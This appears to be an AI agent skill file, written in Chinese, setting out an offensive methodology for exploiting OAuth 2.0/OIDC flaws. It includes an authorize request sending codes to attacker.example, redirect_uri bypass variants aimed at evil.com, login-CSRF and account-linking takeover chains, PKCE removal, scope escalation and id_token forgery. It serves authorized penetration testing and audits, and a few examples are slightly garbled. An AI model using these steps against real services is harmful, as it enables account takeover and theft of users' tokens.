---
name: oauth-oidc-misconfiguration
description: |
  OAuth 2.0 / OIDC 流程配置缺陷方法学与决策树。覆盖 redirect_uri 校验差异（前缀/路径/协议/子域绕过）、
  implicit 流 token 泄露、authorization code 劫持、state/nonce CSRF、PKCE 缺失或弱化、scope 升级与
  consent 绕过、OIDC nonce 复用、account linking 账号绑定注入、动态 client 注册滥用、
  device flow 与资源服务器直接打。触发场景：目标用 OAuth 登录(第三方登录/SSO/OpenID Connect)、
  redirect_uri 参数可改、看到 implicit/token response_type、state 缺失或弱随机、PKCE 字段可重组、
  scope 范围超出授权、token 回显前端、登录后账号绑定可注入、CTF OAuth lab、
  AAD/Okta/Auth0/Authing/Keycloak 配置审计时使用。关键词：OAuth redirect_uri、
  authorization code、implicit grant、state CSRF、PKCE、OIDC nonce、scope upgrade、account linking。
---

# SKILL: OAuth/OIDC Misconfiguration — 授权流程攻击

你处理的是"目标用 OAuth2/OIDC 做登录或 API 授权，流程里 redirect_uri/state/PKCE/scope/nonce/account-binding 某环节配置不严，导致 token 被劫持或账号被接管"。

**核心原则**：先画清楚三角色流转（RP 客户端 / IdP 授权服务器 / RS 资源服务器），再逐环节验证：
**redirect_uri 必须严格精确匹配**（多为前缀/协议/子域绕过）、**state 必须绑定会话且强随机**、**PKCE 必须强制且 S256**、**token 不回显前端**（authorization code 流）、**scope 后端必须二次校验**。哪一环松就打哪一环。

---

## 0. QUICK START 第一发

把目标授权 URL 的 `redirect_uri` 改成你控制的域（或同源路径变体），看 IdP 是否还回 code：

```
GET /authorize?response_type=code&client_id=APP&redirect_uri=https://attacker.example&state=x HTTP/1.1
```
- 跳到 attacker.example 并收到 `?code=...` → **redirect_uri 校验缺陷**（最严重，直接劫持他人 code）
- 拒绝 → 试试子域/路径/协议变体（见下）

---

## 1. redirect_uri 校验绕过决策树

```
redirect_uri 校验方式？
├─ 完全精确匹配（白名单单条） → 多半不行，放弃或测编码绕过
├─ 前缀匹配（startswith）
│   → 注册 attacker 关联的合法前缀子路径
│   例：白名单 https://app.target.com → 改 https://app.target.com.evil.com（子域）
│       或 https://app.target.com/redirect?next=https://evil.com（开放重定向链）
├─ 路径前缀漏洞
│   → https://target.com.evil.com（尾点）
│   → https://target.com@evil.com（用户信息段）
│   → https://target.com redirect_uri=https://evil.com（路径参数）
│   → https://evil.com/x#@target.com（片段注入）
├─ 协议宽松
│   → redirect_uri=javascript:...（旧浏览器可执行）
│   → redirect_uri=data:...
│   → redirect_uri=//evil.com（协议相对）
└─ 编码/双重编码
    → redirect_uri=https://target.com%23.evil.com
    → 双重 URL 编码绕黑名单字符
```

**配合开放重定向**：若 target 自身有 `https://target.com/redirect?next=URL`，把它作为 redirect_uri，next 指向 attacker → code 经 target 转发到 attacker。这是**最常见的真实链**。

## 2. response_type / 流程缺陷

| response_type | 问题 | 攻击 |
|---|---|---|
| `code` | code 劫持（靠 redirect_uri） + PKCE 缺失 | 中间人收 code 后换 token |
| `token`（implicit） | token 直接回显前端 URL #fragment | referrer/历史/JS 读取泄露 |
| `id_token`（OIDC implicit） | id_token 前端可见，注入 claims | nonce 复用 →账户接管 |
| `code token` / `code id_token`（hybrid） | 多重 token，校验关联松 | 各 token 单独打 |

**关键**：implicit 流 token 在 URL fragment，查 Referer 头是否泄露给第三方图片/脚本，或第三方 JS 能读 location.hash。

## 3. state / nonce CSRF

```
state 校验？
├─ 缺失 → 可发起登录 CSRF（把受害者账号绑到我的 session 的 code）
│   受害者点我预构造的授权链接 → 用我的 code 登录他账号 → 反过来我登他账号
├─ 弱随机/可预测 → 同上
└─ 强随机且绑定会话 → 再看 PKCE 与 nonce
```

**登录 CSRF 链**：我发起授权拿 code（不换 token）→ 把含 code 的 redirect URL 发给受害者 → 受害者浏览器在我的 session 下完成登录 → 我后续用该 session 操作受害者账号。

## 4. PKCE 缺失或弱化

```
PKCE 状态？
├─ 无 PKCE + code 流 + redirect_uri 弱 → 直接劫 code 换 token
├─ PKCE plain（method=plain） → 等于无 PKCE，code_verifier 可预测
├─ PKCE S256 但 code_challenge 可控/可复用 → 看 IdP 是否强制绑定
└─ PKCE S256 且绑定 → PKCE 这环硬，转打 redirect_uri/state
```

**测试**：删掉 `code_challenge` 参数看 IdP 是否还接受（接受 = PKCE 非强制）。

## 5. scope 升级与 consent 绕过

```
scope 校验在哪？
├─ 仅前端校验 → 后端 RS 不验，直接请求高权限 scope
│   构造 authorize?scope=openid admin read:all → IdP 给 code → RS 接 token 直接用
├─ IdP 校验但 RS 不校验 → token 自带 scope 但 RS 不查，越权访问他资源
├─ consent 页可绕（prompt=none 自动同意）→ 弱化用户感知
└─ scope 与 client 注册范围不匹配但 IdP 不拦 → 注册时低权限，请求时高权限
```

## 6. OIDC 特有：nonce / id_token

```
nonce？
├─ 缺失或复用 → id_token 可重放/注入
├─ id_token 签名弱（RS256 可降级 HS256 混淆，或 alg=none）→ 伪造 id_token
├─ id_token audience 未校验 → 跨 client 重放
└─ claims 注入（nore 自定义 claims 可控）→ 注入 sub/email 实现登录他人账号
```

**JWT 算法混淆**回指 [jwt-oauth-token-attacks](../jwt-oauth-token-attacks/SKILL.md)。

## 7. account linking / 账号绑定注入

目标支持"登录后绑定第三方"时：
```
我的账号(A) → 发起绑定 attacker 控制的 OAuth(B)
受害者登录 target(C) → 我诱导 C 走"绑定 OAuth"流程但 code 用 A 的
→ C 账号被绑定到我的 OAuth（A）→ 我用 A OAuth 登录进 C 账号
```
本质是绑定流程缺 state 绑定到当前用户会话。

## 8. 动态 client 注册（DCR）滥用

OIDC DCR 端点（`/register`）若无需认证或鉴权弱：
- 注册新 client，redirect_uri 随意填 → 任意 redirect_uri 合法
- 注册 client 读他 client 元数据（盗 client_secret）

测试 `POST /register` 是否开放。

## 9. 资源服务器（RS）直接打

拿到任意 access_token 后：
- RS 是否校 token audience/client_id？不校 → 任意 client 的 token 可访问
- token 是否 bound 到特定会话/设备？不 bound → 重放
- RS 反射 token claims 到响应 → 可能注入

## 10. 升级路径

```
确认 OAuth 缺陷
├─ redirect_uri 劫 code → 换 token → 调 RS API → 受害者账号接管
├─ implicit token 泄露 → referrer/JS 偷 → 调 API
├─ state CSRF 登录 → 受害者账号被我 session 绑定
├─ PKCE 缺失 + MITM → 劫 code
├─ scope 升级 → 越权 RS 资源
├─ id_token 伪造（alg 混淆）→ 登录任意账号
└─ account linking → 受害者账号接管
```

---

## 必须避免的坑

1. **画清三角色再打**——RP/IdP/RS 角色混淆会打错端点。先确认每个 endpoint 属于谁。
2. **redirect_uri 必须实测**——文档说严格未必代码严格，逐变体发请求看 IdP 响应。
3. **state 登录 CSRF 需要受害者交互**——不是直接拿 token，是把受害者绑到我的授权，需钓鱼触发。
4. **PKCE 是 code 流的最后一道防线**——IdP 强制 S256 时 redirect_uri 劫了 code 也换不了 token，先测 PKCE 强制性。
5. **id_token ≠ access_token**——id_token 是给 RP 验身份的，access_token 才打 RS。混淆会导致打错端点。
6. **动态注册端点是金矿**——`/register` 开放比 redirect_uri 绕过更严重，先测它。
7. **token 回显前端即泄露**——implicit 流的 URL fragment 会进 history/referer，配 OOB 验证泄露面。

## Reference 文件使用指南

| 场景 | 读取文件 | 触发条件 |
|---|---|---|
| redirect_uri 绕过变体大全 + 各 IdP 实现差异 | `references/redirect-bypass.md` | 第一发被拒，要逐变体试 |
| token 劫持后的 RS 利用与 scope/audience 越权 | `references/token-abuse.md` | 拿到 code/token 后打 RS |

## 与其他 skill 的关系

- JWT 算法混淆/签名伪造/claims 注入 → `jwt-oauth-token-attacks`（id_token/access_token 都是 JWT）
- 跨域 token 泄露配 CORS 缺陷 → `cors-cross-origin-misconfiguration`
- 拿到 access_token 调 API 后 → 业务越权/SSRF（`ssrf-server-side-request-forgery`）
- 企业 SSO（非 OAuth，用 SAML）→ `saml-sso-assertion-attacks`
- 全方法学路由 → `pentest-playbook`
